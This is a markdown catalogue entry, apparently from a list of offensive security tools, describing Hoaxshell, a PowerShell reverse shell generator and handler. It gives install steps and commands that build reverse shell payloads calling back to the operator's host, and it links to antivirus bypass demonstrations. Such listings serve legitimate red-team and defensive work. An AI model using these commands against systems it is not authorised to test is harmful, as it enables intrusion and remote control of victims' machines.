---
name: "Hoaxshell"
url: "https://github.com/t3l3machus/hoaxshell"
tagline: "PowerShell reverse shell"
order: 9
added: 2023-04-04
---

A Windows reverse shell payload generator and handler that abuses the http(s) protocol to establish a beacon-like reverse shell.

**Install:** 

```bash
git clone https://github.com/t3l3machus/hoaxshell
cd ./hoaxshell
sudo pip3 install -r requirements.txt
chmod +x hoaxshell.py
```

**Usage:** 

```bash
# Payload that utilizes Invoke-Expression (default)
sudo python3 hoaxshell.py -s <your_ip>

# Payload that writes and executes commands from a file
sudo python3 hoaxshell.py -s <your_ip> -x "C:\Users\\\$env:USERNAME\.local\hack.ps1"

# Encrypted shell session with a trusted certificate
sudo python3 hoaxshell.py -s <your.domain.com> -t -c </path/to/cert.pem> -k <path/to/key.pem>
```

Full usage documentation [here](https://github.com/t3l3machus/hoaxshell#usage).

[Usage Demo - YouTube](https://www.youtube.com/watch?v=SEufgD5UxdU)

[Hoaxshell vs AV](https://github.com/t3l3machus/hoaxshell#av-bypass-pocs)

![image](https://user-images.githubusercontent.com/100603074/229649767-817d838c-891d-4a33-b494-9249f3a2f404.png)

*Image used from https://github.com/t3l3machus/hoaxshell*
